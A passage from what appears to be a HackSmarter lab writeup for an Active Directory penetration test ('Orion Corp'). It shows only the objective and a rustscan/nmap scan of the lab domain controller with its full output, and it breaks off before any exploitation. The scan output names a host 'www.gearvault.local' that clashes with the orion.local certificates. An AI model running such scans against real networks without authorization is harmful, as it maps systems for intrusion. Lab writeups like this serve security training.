---
title: "HackSmarter: Orion Corp"
description: Full writeup for Orion Corp on HackSmarter
date: 2026-11-13
tags:
  - hacksmarter
  - AD
image: /assets/img/posts/orioncorp/cover.png
difficulty: start
categories:
  - Writeups
  - HackSmarter
  - AD Exploitation
author: tr3m0x
permalink: /blog/writeups/hsm/orioncorp/
published: true
---

## Objective

Orion Corp has hired you to perform an internal penetration test against two machines within their network. Your task is to identify all vulnerabilities and (if possible) elevate your privileges to Domain Admin.

### Initial Access

The client has provided you with VPN access to their network, but no credentials.

### Corp-Lan

The scope contains two assets: the IT workstation and the domain controller.

![corp-lan](/assets/img/posts/orioncorp/corp-lan.png)

## Reconnaissance

### Port Scanning

I started with a port scan to identify exposed services on both hosts.

First, I scanned the domain controller.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Orion]
└─$ sudo rustscan -b 500 -a 10.0.0.5 --ulimit 5000 -- -Pn -sCV -O -oN dc.nmap
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: http://discord.skerritt.blog         :
: https://github.com/RustScan/RustScan :
 --------------------------------------
Scanning ports like it's my full-time job. Wait, it is.

[~] The config file is expected to be at "/root/.rustscan.toml"
[~] Automatically increasing ulimit value to 5000.
Open 10.0.0.5:53
Open 10.0.0.5:88
Open 10.0.0.5:135
Open 10.0.0.5:139
Open 10.0.0.5:389
Open 10.0.0.5:445
Open 10.0.0.5:464
Open 10.0.0.5:593
Open 10.0.0.5:636
Open 10.0.0.5:3268
Open 10.0.0.5:3269
Open 10.0.0.5:3389
Open 10.0.0.5:5985
Open 10.0.0.5:9389
Open 10.0.0.5:49664
Open 10.0.0.5:49666
Open 10.0.0.5:49667
Open 10.0.0.5:49668
Open 10.0.0.5:49679
Open 10.0.0.5:49680
Open 10.0.0.5:49696
Open 10.0.0.5:49738
Open 10.0.0.5:49744
Open 10.0.0.5:49776
[~] Starting Script(s)
[>] Running script "nmap -vvv -p {{port}} -{{ipversion}} {{ip}} -Pn -sCV -O -oN dc.nmap" on ip 10.0.0.5
Depending on the complexity of the script, results may take some time to appear.
[~] Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-05 13:03 +0000
NSE: Loaded 158 scripts for scanning.
NSE: Script Pre-scanning.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 13:03
Completed NSE at 13:03, 0.00s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 13:03
Completed NSE at 13:03, 0.00s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 13:03
Completed NSE at 13:03, 0.00s elapsed
mass_dns: Using DNS server 127.0.0.53
Initiating Parallel DNS resolution of 1 host. at 13:03
Completed Parallel DNS resolution of 1 host. at 13:03, 0.00s elapsed
Initiating SYN Stealth Scan at 13:03
Scanning www.gearvault.local (10.0.0.5) [24 ports]
Discovered open port 53/tcp on 10.0.0.5
Discovered open port 139/tcp on 10.0.0.5
Discovered open port 135/tcp on 10.0.0.5
Discovered open port 445/tcp on 10.0.0.5
Discovered open port 3269/tcp on 10.0.0.5
Discovered open port 3389/tcp on 10.0.0.5
Discovered open port 636/tcp on 10.0.0.5
Discovered open port 49664/tcp on 10.0.0.5
Discovered open port 49668/tcp on 10.0.0.5
Discovered open port 464/tcp on 10.0.0.5
Discovered open port 49667/tcp on 10.0.0.5
Discovered open port 3268/tcp on 10.0.0.5
Discovered open port 593/tcp on 10.0.0.5
Discovered open port 49744/tcp on 10.0.0.5
Discovered open port 88/tcp on 10.0.0.5
Discovered open port 389/tcp on 10.0.0.5
Discovered open port 49776/tcp on 10.0.0.5
Discovered open port 49696/tcp on 10.0.0.5
Discovered open port 49738/tcp on 10.0.0.5
Discovered open port 49680/tcp on 10.0.0.5
Discovered open port 5985/tcp on 10.0.0.5
Discovered open port 49666/tcp on 10.0.0.5
Discovered open port 9389/tcp on 10.0.0.5
Discovered open port 49679/tcp on 10.0.0.5
Completed SYN Stealth Scan at 13:03, 0.26s elapsed (24 total ports)
Initiating Service scan at 13:03
Scanning 24 services on www.gearvault.local (10.0.0.5)
Completed Service scan at 13:04, 62.05s elapsed (24 services on 1 host)
Initiating OS detection (try #1) against www.gearvault.local (10.0.0.5)
Retrying OS detection (try #2) against www.gearvault.local (10.0.0.5)
NSE: Script scanning 10.0.0.5.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 13:05
Completed NSE at 13:05, 20.07s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 13:05
Completed NSE at 13:05, 2.53s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 13:05
Completed NSE at 13:05, 0.00s elapsed
Nmap scan report for www.gearvault.local (10.0.0.5)
Host is up, received user-set (0.13s latency).
Scanned at 2026-12-05 13:03:53 UTC for 90s

PORT      STATE SERVICE       REASON          VERSION
53/tcp    open  domain        syn-ack ttl 127 Simple DNS Plus
88/tcp    open  kerberos-sec  syn-ack ttl 127 Microsoft Windows Kerberos (server time: 2026-12-05 13:04:00Z)
135/tcp   open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
139/tcp   open  netbios-ssn   syn-ack ttl 127 Microsoft Windows netbios-ssn
389/tcp   open  ldap          syn-ack ttl 127 Microsoft Windows Active Directory LDAP (Domain: orion.local, Site: Default-First-Site-Name)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=DC01.orion.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.orion.local
| Issuer: commonName=orion-DC01-CA/domainComponent=orion
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-10-03T16:27:30
| Not valid after:  2027-10-03T16:27:30
| MD5:     4a14 7363 1a5a 86ec ed24 876c feeb 6666
| SHA-1:   13c6 0c15 90e5 144a 9274 fc8c 7bc4 b1d2 8fbc 5f45
| SHA-256: 0ef1 1b2f 5005 fd57 fd68 8352 55de a90f ceec 2915 bb9f 2670 0fe6 8d8b f5d3 980b
| -----BEGIN CERTIFICATE-----
| MIIGKTCCBRGgAwIBAgITQwAAAAIajE0DoiMyvwAAAAAAAjANBgkqhkiG9w0BAQsF
| ADBGMRUwEwYKCZImiZPyLGQBGRYFbG9jYWwxFTATBgoJkiaJk/IsZAEZFgVvcmlv
| bjEWMBQGA1UEAxMNb3Jpb24tREMwMS1DQTAeFw0yNjEwMDMxNjI3MzBaFw0yNzEw
| MDMxNjI3MzBaMBsxGTAXBgNVBAMTEERDMDEub3Jpb24ubG9jYWwwggEiMA0GCSqG
| SIb3DQEBAQUAA4IBDwAwggEKAoIBAQDThWRF/wk3Zq4Cn7JugEwVfGXT1Rn/cTK5
| v7+CusuC+TkVbegdPY9LmCM894Fl/Qzy18+6cA8YbA0KoNHLJut/dpjidh2TQ0N+
| E/S970+4oSUbBV52DqQtfw1TzSghe8juN5oNb99G/yr2FMpU/0kBFVzNwNmkZCYG
| hjsTG6b2hh5SRmcsodzHigMoQ64Wn4NUz86KMn9ujLDVZm2tXZZDxTEHJrI/e0FV
| D755IJB0dDE/V1UT4W4T33o8/fvbp7ds7tgkF3LSn1Xeeor7rGe8/7IAoqi30L6g
| 3YTf8Kf7hXU6xgNWGQQXFRLE1NnZw3/FIwu5Hb6ZYXsfI2+Pu+X5AgMBAAGjggM5
| MIIDNTAvBgkrBgEEAYI3FAIEIh4gAEQAbwBtAGEAaQBuAEMAbwBuAHQAcgBvAGwA
| bABlAHIwHQYDVR0lBBYwFAYIKwYBBQUHAwIGCCsGAQUFBwMBMA4GA1UdDwEB/wQE
| AwIFoDB4BgkqhkiG9w0BCQ8EazBpMA4GCCqGSIb3DQMCAgIAgDAOBggqhkiG9w0D
| BAICAIAwCwYJYIZIAWUDBAEqMAsGCWCGSAFlAwQBLTALBglghkgBZQMEAQIwCwYJ
| YIZIAWUDBAEFMAcGBSsOAwIHMAoGCCqGSIb3DQMHMB0GA1UdDgQWBBTwHbbTM0z+
| vA2OasZS48gWkgqeQDAfBgNVHSMEGDAWgBSum2+bOr/0T0PVFeKKAQf5l8LPbDCB
| yAYDVR0fBIHAMIG9MIG6oIG3oIG0hoGxbGRhcDovLy9DTj1vcmlvbi1EQzAxLUNB
| LENOPURDMDEsQ049Q0RQLENOPVB1YmxpYyUyMEtleSUyMFNlcnZpY2VzLENOPVNl
| cnZpY2VzLENOPUNvbmZpZ3VyYXRpb24sREM9b3Jpb24sREM9bG9jYWw/Y2VydGlm
| aWNhdGVSZXZvY2F0aW9uTGlzdD9iYXNlP29iamVjdENsYXNzPWNSTERpc3RyaWJ1
| dGlvblBvaW50MIG/BggrBgEFBQcBAQSBsjCBrzCBrAYIKwYBBQUHMAKGgZ9sZGFw
| Oi8vL0NOPW9yaW9uLURDMDEtQ0EsQ049QUlBLENOPVB1YmxpYyUyMEtleSUyMFNl
| cnZpY2VzLENOPVNlcnZpY2VzLENOPUNvbmZpZ3VyYXRpb24sREM9b3Jpb24sREM9
| bG9jYWw/Y0FDZXJ0aWZpY2F0ZT9iYXNlP29iamVjdENsYXNzPWNlcnRpZmljYXRp
| b25BdXRob3JpdHkwPAYDVR0RBDUwM6AfBgkrBgEEAYI3GQGgEgQQWUEyrJTsHEC8
| VXhwZm3iUIIQREMwMS5vcmlvbi5sb2NhbDBOBgkrBgEEAYI3GQIEQTA/oD0GCisG
| AQQBgjcZAgGgLwQtUy0xLTUtMjEtMjg1MDM3NTI0LTM4MDA3NTg1ODctMzY0MTQz
| OTc5Mi0xMDAwMA0GCSqGSIb3DQEBCwUAA4IBAQAdqxYrPR2cixMj4ADcEoY5SShK
| JYF8AjU46vMHACQeuEH/q+PkRbZwV5fd67O76LGk9IxPSFRvjnuXBfb9kTEp1zeF
| 58qnP26CCnY1FBxkzxD56m879jI327wQns+ybEM3NjAyHlL2ygrFYtJ5giAS/i2/
| pg6RfKBXj8w7D5hh75+1Rt53U7JrdlXhTl/XMrAveJKgRo1lUFv3uUGRGA/6LAwB
| nSp2GGyQR3iDFJT3edgyJwhCrtSFMafOV4hRx4mLNXAXdp4U4aBJ9/Tm/G9eRvLK
| w13O76EY2DrDiQjoea8i/qVOMHsHac3LL07jot22W0CCtqIkj4MUMuLbTiMy
|_-----END CERTIFICATE-----
445/tcp   open  microsoft-ds? syn-ack ttl 127
464/tcp   open  kpasswd5?     syn-ack ttl 127
593/tcp   open  ncacn_http    syn-ack ttl 127 Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap      syn-ack ttl 127 Microsoft Windows Active Directory LDAP (Domain: orion.local, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC01.orion.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.orion.local
| Issuer: commonName=orion-DC01-CA/domainComponent=orion
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-10-03T16:27:30
| Not valid after:  2027-10-03T16:27:30
| MD5:     4a14 7363 1a5a 86ec ed24 876c feeb 6666
| SHA-1:   13c6 0c15 90e5 144a 9274 fc8c 7bc4 b1d2 8fbc 5f45
| SHA-256: 0ef1 1b2f 5005 fd57 fd68 8352 55de a90f ceec 2915 bb9f 2670 0fe6 8d8b f5d3 980b
| -----BEGIN CERTIFICATE-----
| MIIGKTCCBRGgAwIBAgITQwAAAAIajE0DoiMyvwAAAAAAAjANBgkqhkiG9w0BAQsF
| ADBGMRUwEwYKCZImiZPyLGQBGRYFbG9jYWwxFTATBgoJkiaJk/IsZAEZFgVvcmlv
| bjEWMBQGA1UEAxMNb3Jpb24tREMwMS1DQTAeFw0yNjEwMDMxNjI3MzBaFw0yNzEw
| MDMxNjI3MzBaMBsxGTAXBgNVBAMTEERDMDEub3Jpb24ubG9jYWwwggEiMA0GCSqG
| SIb3DQEBAQUAA4IBDwAwggEKAoIBAQDThWRF/wk3Zq4Cn7JugEwVfGXT1Rn/cTK5
| v7+CusuC+TkVbegdPY9LmCM894Fl/Qzy18+6cA8YbA0KoNHLJut/dpjidh2TQ0N+
| E/S970+4oSUbBV52DqQtfw1TzSghe8juN5oNb99G/yr2FMpU/0kBFVzNwNmkZCYG
| hjsTG6b2hh5SRmcsodzHigMoQ64Wn4NUz86KMn9ujLDVZm2tXZZDxTEHJrI/e0FV
| D755IJB0dDE/V1UT4W4T33o8/fvbp7ds7tgkF3LSn1Xeeor7rGe8/7IAoqi30L6g
| 3YTf8Kf7hXU6xgNWGQQXFRLE1NnZw3/FIwu5Hb6ZYXsfI2+Pu+X5AgMBAAGjggM5
| MIIDNTAvBgkrBgEEAYI3FAIEIh4gAEQAbwBtAGEAaQBuAEMAbwBuAHQAcgBvAGwA
| bABlAHIwHQYDVR0lBBYwFAYIKwYBBQUHAwIGCCsGAQUFBwMBMA4GA1UdDwEB/wQE
| AwIFoDB4BgkqhkiG9w0BCQ8EazBpMA4GCCqGSIb3DQMCAgIAgDAOBggqhkiG9w0D
| BAICAIAwCwYJYIZIAWUDBAEqMAsGCWCGSAFlAwQBLTALBglghkgBZQMEAQIwCwYJ
| YIZIAWUDBAEFMAcGBSsOAwIHMAoGCCqGSIb3DQMHMB0GA1UdDgQWBBTwHbbTM0z+
| vA2OasZS48gWkgqeQDAfBgNVHSMEGDAWgBSum2+bOr/0T0PVFeKKAQf5l8LPbDCB
| yAYDVR0fBIHAMIG9MIG6oIG3oIG0hoGxbGRhcDovLy9DTj1vcmlvbi1EQzAxLUNB
| LENOPURDMDEsQ049Q0RQLENOPVB1YmxpYyUyMEtleSUyMFNlcnZpY2VzLENOPVNl
| cnZpY2VzLENOPUNvbmZpZ3VyYXRpb24sREM9b3Jpb24sREM9bG9jYWw/Y2VydGlm
| aWNhdGVSZXZvY2F0aW9uTGlzdD9iYXNlP29iamVjdENsYXNzPWNSTERpc3RyaWJ1
| dGlvblBvaW50MIG/BggrBgEFBQcBAQSBsjCBrzCBrAYIKwYBBQUHMAKGgZ9sZGFw
| Oi8vL0NOPW9yaW9uLURDMDEtQ0EsQ049QUlBLENOPVB1YmxpYyUyMEtleSUyMFNl
| cnZpY2VzLENOPVNlcnZpY2VzLENOPUNvbmZpZ3VyYXRpb24sREM9b3Jpb24sREM9
| bG9jYWw/Y0FDZXJ0aWZpY2F0ZT9iYXNlP29iamVjdENsYXNzPWNlcnRpZmljYXRp
| b25BdXRob3JpdHkwPAYDVR0RBDUwM6AfBgkrBgEEAYI3GQGgEgQQWUEyrJTsHEC8
| VXhwZm3iUIIQREMwMS5vcmlvbi5sb2NhbDBOBgkrBgEEAYI3GQIEQTA/oD0GCisG
| AQQBgjcZAgGgLwQtUy0xLTUtMjEtMjg1MDM3NTI0LTM4MDA3NTg1ODctMzY0MTQz
| OTc5Mi0xMDAwMA0GCSqGSIb3DQEBCwUAA4IBAQAdqxYrPR2cixMj4ADcEoY5SShK
| JYF8AjU46vMHACQeuEH/q+PkRbZwV5fd67O76LGk9IxPSFRvjnuXBfb9kTEp1zeF
| 58qnP26CCnY1FBxkzxD56m879jI327wQns+ybEM3NjAyHlL2ygrFYtJ5giAS/i2/
| pg6RfKBXj8w7D5hh75+1Rt53U7JrdlXhTl/XMrAveJKgRo1lUFv3uUGRGA/6LAwB
| nSp2GGyQR3iDFJT3edgyJwhCrtSFMafOV4hRx4mLNXAXdp4U4aBJ9/Tm/G9eRvLK
| w13O76EY2DrDiQjoea8i/qVOMHsHac3LL07jot22W0CCtqIkj4MUMuLbTiMy
|_-----END CERTIFICATE-----
|_ssl-date: TLS randomness does not represent time
3268/tcp  open  ldap          syn-ack ttl 127 Microsoft Windows Active Directory LDAP (Domain: orion.local, Site: Default-First-Site-Name)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=DC01.orion.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.orion.local
| Issuer: commonName=orion-DC01-CA/domainComponent=orion
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-10-03T16:27:30
| Not valid after:  2027-10-03T16:27:30
| MD5:     4a14 7363 1a5a 86ec ed24 876c feeb 6666
| SHA-1:   13c6 0c15 90e5 144a 9274 fc8c 7bc4 b1d2 8fbc 5f45
| SHA-256: 0ef1 1b2f 5005 fd57 fd68 8352 55de a90f ceec 2915 bb9f 2670 0fe6 8d8b f5d3 980b
| -----BEGIN CERTIFICATE-----
| MIIGKTCCBRGgAwIBAgITQwAAAAIajE0DoiMyvwAAAAAAAjANBgkqhkiG9w0BAQsF
| ADBGMRUwEwYKCZImiZPyLGQBGRYFbG9jYWwxFTATBgoJkiaJk/IsZAEZFgVvcmlv
| bjEWMBQGA1UEAxMNb3Jpb24tREMwMS1DQTAeFw0yNjEwMDMxNjI3MzBaFw0yNzEw
| MDMxNjI3MzBaMBsxGTAXBgNVBAMTEERDMDEub3Jpb24ubG9jYWwwggEiMA0GCSqG
| SIb3DQEBAQUAA4IBDwAwggEKAoIBAQDThWRF/wk3Zq4Cn7JugEwVfGXT1Rn/cTK5
| v7+CusuC+TkVbegdPY9LmCM894Fl/Qzy18+6cA8YbA0KoNHLJut/dpjidh2TQ0N+
| E/S970+4oSUbBV52DqQtfw1TzSghe8juN5oNb99G/yr2FMpU/0kBFVzNwNmkZCYG
| hjsTG6b2hh5SRmcsodzHigMoQ64Wn4NUz86KMn9ujLDVZm2tXZZDxTEHJrI/e0FV
| D755IJB0dDE/V1UT4W4T33o8/fvbp7ds7tgkF3LSn1Xeeor7rGe8/7IAoqi30L6g
| 3YTf8Kf7hXU6xgNWGQQXFRLE1NnZw3/FIwu5Hb6ZYXsfI2+Pu+X5AgMBAAGjggM5
| MIIDNTAvBgkrBgEEAYI3FAIEIh4gAEQAbwBtAGEAaQBuAEMAbwBuAHQAcgBvAGwA
| bABlAHIwHQYDVR0lBBYwFAYIKwYBBQUHAwIGCCsGAQUFBwMBMA4GA1UdDwEB/wQE
| AwIFoDB4BgkqhkiG9w0BCQ8EazBpMA4GCCqGSIb3DQMCAgIAgDAOBggqhkiG9w0D
| BAICAIAwCwYJYIZIAWUDBAEqMAsGCWCGSAFlAwQBLTALBglghkgBZQMEAQIwCwYJ
| YIZIAWUDBAEFMAcGBSsOAwIHMAoGCCqGSIb3DQMHMB0GA1UdDgQWBBTwHbbTM0z+
| vA2OasZS48gWkgqeQDAfBgNVHSMEGDAWgBSum2+bOr/0T0PVFeKKAQf5l8LPbDCB
| yAYDVR0fBIHAMIG9MIG6oIG3oIG0hoGxbGRhcDovLy9DTj1vcmlvbi1EQzAxLUNB
| LENOPURDMDEsQ049Q0RQLENOPVB1YmxpYyUyMEtleSUyMFNlcnZpY2VzLENOPVNl
| cnZpY2VzLENOPUNvbmZpZ3VyYXRpb24sREM9b3Jpb24sREM9bG9jYWw/Y2VydGlm
| aWNhdGVSZXZvY2F0aW9uTGlzdD9iYXNlP29iamVjdENsYXNzPWNSTERpc3RyaWJ1
| dGlvblBvaW50MIG/BggrBgEFBQcBAQSBsjCBrzCBrAYIKwYBBQUHMAKGgZ9sZGFw
| Oi8vL0NOPW9yaW9uLURDMDEtQ0EsQ049QUlBLENOPVB1YmxpYyUyMEtleSUyMFNl
| cnZpY2VzLENOPVNlcnZpY2VzLENOPUNvbmZpZ3VyYXRpb24sREM9b3Jpb24sREM9
| bG9jYWw/Y0FDZXJ0aWZpY2F0ZT9iYXNlP29iamVjdENsYXNzPWNlcnRpZmljYXRp
| b25BdXRob3JpdHkwPAYDVR0RBDUwM6AfBgkrBgEEAYI3GQGgEgQQWUEyrJTsHEC8
| VXhwZm3iUIIQREMwMS5vcmlvbi5sb2NhbDBOBgkrBgEEAYI3GQIEQTA/oD0GCisG
| AQQBgjcZAgGgLwQtUy0xLTUtMjEtMjg1MDM3NTI0LTM4MDA3NTg1ODctMzY0MTQz
| OTc5Mi0xMDAwMA0GCSqGSIb3DQEBCwUAA4IBAQAdqxYrPR2cixMj4ADcEoY5SShK
| JYF8AjU46vMHACQeuEH/q+PkRbZwV5fd67O76LGk9IxPSFRvjnuXBfb9kTEp1zeF
| 58qnP26CCnY1FBxkzxD56m879jI327wQns+ybEM3NjAyHlL2ygrFYtJ5giAS/i2/
| pg6RfKBXj8w7D5hh75+1Rt53U7JrdlXhTl/XMrAveJKgRo1lUFv3uUGRGA/6LAwB
| nSp2GGyQR3iDFJT3edgyJwhCrtSFMafOV4hRx4mLNXAXdp4U4aBJ9/Tm/G9eRvLK
| w13O76EY2DrDiQjoea8i/qVOMHsHac3LL07jot22W0CCtqIkj4MUMuLbTiMy
|_-----END CERTIFICATE-----
3269/tcp  open  ssl/ldap      syn-ack ttl 127 Microsoft Windows Active Directory LDAP (Domain: orion.local, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC01.orion.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.orion.local
| Issuer: commonName=orion-DC01-CA/domainComponent=orion
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-10-03T16:27:30
| Not valid after:  2027-10-03T16:27:30
| MD5:     4a14 7363 1a5a 86ec ed24 876c feeb 6666
| SHA-1:   13c6 0c15 90e5 144a 9274 fc8c 7bc4 b1d2 8fbc 5f45
| SHA-256: 0ef1 1b2f 5005 fd57 fd68 8352 55de a90f ceec 2915 bb9f 2670 0fe6 8d8b f5d3 980b
| -----BEGIN CERTIFICATE-----
| MIIGKTCCBRGgAwIBAgITQwAAAAIajE0DoiMyvwAAAAAAAjANBgkqhkiG9w0BAQsF
| ADBGMRUwEwYKCZImiZPyLGQBGRYFbG9jYWwxFTATBgoJkiaJk/IsZAEZFgVvcmlv
| bjEWMBQGA1UEAxMNb3Jpb24tREMwMS1DQTAeFw0yNjEwMDMxNjI3MzBaFw0yNzEw
| MDMxNjI3MzBaMBsxGTAXBgNVBAMTEERDMDEub3Jpb24ubG9jYWwwggEiMA0GCSqG
| SIb3DQEBAQUAA4IBDwAwggEKAoIBAQDThWRF/wk3Zq4Cn7JugEwVfGXT1Rn/cTK5
| v7+CusuC+TkVbegdPY9LmCM894Fl/Qzy18+6cA8YbA0KoNHLJut/dpjidh2TQ0N+
| E/S970+4oSUbBV52DqQtfw1TzSghe8juN5oNb99G/yr2FMpU/0kBFVzNwNmkZCYG
| hjsTG6b2hh5SRmcsodzHigMoQ64Wn4NUz86KMn9ujLDVZm2tXZZDxTEHJrI/e0FV
| D755IJB0dDE/V1UT4W4T33o8/fvbp7ds7tgkF3LSn1Xeeor7rGe8/7IAoqi30L6g
| 3YTf8Kf7hXU6xgNWGQQXFRLE1NnZw3/FIwu5Hb6ZYXsfI2+Pu+X5AgMBAAGjggM5
| MIIDNTAvBgkrBgEEAYI3FAIEIh4gAEQAbwBtAGEAaQBuAEMAbwBuAHQAcgBvAGwA
| bABlAHIwHQYDVR0lBBYwFAYIKwYBBQUHAwIGCCsGAQUFBwMBMA4GA1UdDwEB/wQE
| AwIFoDB4BgkqhkiG9w0BCQ8EazBpMA4GCCqGSIb3DQMCAgIAgDAOBggqhkiG9w0D
| BAICAIAwCwYJYIZIAWUDBAEqMAsGCWCGSAFlAwQBLTALBglghkgBZQMEAQIwCwYJ
| YIZIAWUDBAEFMAcGBSsOAwIHMAoGCCqGSIb3DQMHMB0GA1UdDgQWBBTwHbbTM0z+
| vA2OasZS48gWkgqeQDAfBgNVHSMEGDAWgBSum2+bOr/0T0PVFeKKAQf5l8LPbDCB
| yAYDVR0fBIHAMIG9MIG6oIG3oIG0hoGxbGRhcDovLy9DTj1vcmlvbi1EQzAxLUNB
| LENOPURDMDEsQ049Q0RQLENOPVB1YmxpYyUyMEtleSUyMFNlcnZpY2VzLENOPVNl
| cnZpY2VzLENOPUNvbmZpZ3VyYXRpb24sREM9b3Jpb24sREM9bG9jYWw/Y2VydGlm
| aWNhdGVSZXZvY2F0aW9uTGlzdD9iYXNlP29iamVjdENsYXNzPWNSTERpc3RyaWJ1
| dGlvblBvaW50MIG/BggrBgEFBQcBAQSBsjCBrzCBrAYIKwYBBQUHMAKGgZ9sZGFw
| Oi8vL0NOPW9yaW9uLURDMDEtQ0EsQ049QUlBLENOPVB1YmxpYyUyMEtleSUyMFNl
| cnZpY2VzLENOPVNlcnZpY2VzLENOPUNvbmZpZ3VyYXRpb24sREM9b3Jpb24sREM9
| bG9jYWw/Y0FDZXJ0aWZpY2F0ZT9iYXNlP29iamVjdENsYXNzPWNlcnRpZmljYXRp
| b25BdXRob3JpdHkwPAYDVR0RBDUwM6AfBgkrBgEEAYI3GQGgEgQQWUEyrJTsHEC8
| VXhwZm3iUIIQREMwMS5vcmlvbi5sb2NhbDBOBgkrBgEEAYI3GQIEQTA/oD0GCisG
| AQQBgjcZAgGgLwQtUy0xLTUtMjEtMjg1MDM3NTI0LTM4MDA3NTg1ODctMzY0MTQz
| OTc5Mi0xMDAwMA0GCSqGSIb3DQEBCwUAA4IBAQAdqxYrPR2cixMj4ADcEoY5SShK
| JYF8AjU46vMHACQeuEH/q+PkRbZwV5fd67O76LGk9IxPSFRvjnuXBfb9kTEp1zeF
| 58qnP26CCnY1FBxkzxD56m879jI327wQns+ybEM3NjAyHlL2ygrFYtJ5giAS/i2/
| pg6RfKBXj8w7D5hh75+1Rt53U7JrdlXhTl/XMrAveJKgRo1lUFv3uUGRGA/6LAwB
| nSp2GGyQR3iDFJT3edgyJwhCrtSFMafOV4hRx4mLNXAXdp4U4aBJ9/Tm/G9eRvLK
| w13O76EY2DrDiQjoea8i/qVOMHsHac3LL07jot22W0CCtqIkj4MUMuLbTiMy
|_-----END CERTIFICATE-----
|_ssl-date: TLS randomness does not represent time
3389/tcp  open  ms-wbt-server syn-ack ttl 127
| ssl-cert: Subject: commonName=DC01.orion.local
| Issuer: commonName=DC01.orion.local
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-10-02T15:11:15
| Not valid after:  2027-04-03T15:11:15
| MD5:     9d39 8b55 1e05 1f19 e69d b919 3911 c884
| SHA-1:   20e9 65f8 6898 b42d 5c56 7903 9eb9 6508 317e 60d0
| SHA-256: 468f 41fd a1ef 7857 a684 9375 ccf7 dd21 9e97 04e8 ba12 76b6 e666 1400 27ff c502
| -----BEGIN CERTIFICATE-----
| MIIC5DCCAcygAwIBAgIQYPd6v+bHRKxDn9kbWBb4IzANBgkqhkiG9w0BAQsFADAb
| MRkwFwYDVQQDExBEQzAxLm9yaW9uLmxvY2FsMB4XDTI2MTAwMjE1MTExNVoXDTI3
| MDQwMzE1MTExNVowGzEZMBcGA1UEAxMQREMwMS5vcmlvbi5sb2NhbDCCASIwDQYJ
| KoZIhvcNAQEBBQADggEPADCCAQoCggEBAKHs4GWoPmcorZYxmXFuBS8LUXcGkRrU
| ryUgIwjSnV18H+3hRm+orG9rXwxaKtzeQlWk2++1V7pX9V+zHkv9FqnbnTEGRgkF
| m1MhwFEjkeiqiZuuKQDGXbZdGExm5GdHkhIZTpgAPdGyFw6B/4qIi3jrf57FVXEb
| NO7znrVnNeS2yUVldp0pbVMIgXrjDrAFkfRD3VSzjuBAsQLNCPPpnQWGeoUM0gVn
| P1SAKbrhwac+ZMbDeKERnDWBjycr5AYOBk3uAcKDb4/dYWvszXMLfO9hqnv7SXoO
| myyO9yEmHyIZKTXlIgcJOzWGNjnHNWH+TSEnwVjkdfkCMIDaPuKeSDUCAwEAAaMk
| MCIwEwYDVR0lBAwwCgYIKwYBBQUHAwEwCwYDVR0PBAQDAgQwMA0GCSqGSIb3DQEB
| CwUAA4IBAQCee6VQD9WkZn4wAcA/vixb8CMkiCU0XdR3x/LD4YYH6QKzi3+AxPZO
| V3/YDaCTFgh+puE5LD71OZlms/G4Ftf+H+EXYNVQ/JSaeKdn8sVFp/oo6lpaL3qu
| DgsafM5UiDsIr6qB+ItiDIZj8gZK6oirMNs1y6MT3I4WjCia0PwYSQq02v4ya+2J
| 5+MfrHTTzPq7Zo1bm5wk7yAbOAApml394T92JDJS0PWg5knQ3RtiS/CQMg9h8kZz
| bTFrakKsfw8JWtm8vO0W9VdWtySxrtXh4NsQfoTzaMLR+wWXbSmxqkAv2vg/qfrd
| T/owA8kx3/pMUOuJrA8WxH56xF9GM0QH
|_-----END CERTIFICATE-----
| rdp-ntlm-info:
|   Target_Name: ORION
|   NetBIOS_Domain_Name: ORION
|   NetBIOS_Computer_Name: DC01
|   DNS_Domain_Name: orion.local
|   DNS_Computer_Name: DC01.orion.local
|   DNS_Tree_Name: orion.local
|   Product_Version: 10.0.26100
|_  System_Time: 2026-12-05T13:05:01+00:00
|_ssl-date: TLS randomness does not represent time
5985/tcp  open  http          syn-ack ttl 127 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
9389/tcp  open  mc-nmf        syn-ack ttl 127 .NET Message Framing
49664/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49666/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49667/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49668/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49679/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49680/tcp open  ncacn_http    syn-ack ttl 127 Microsoft Windows RPC over HTTP 1.0
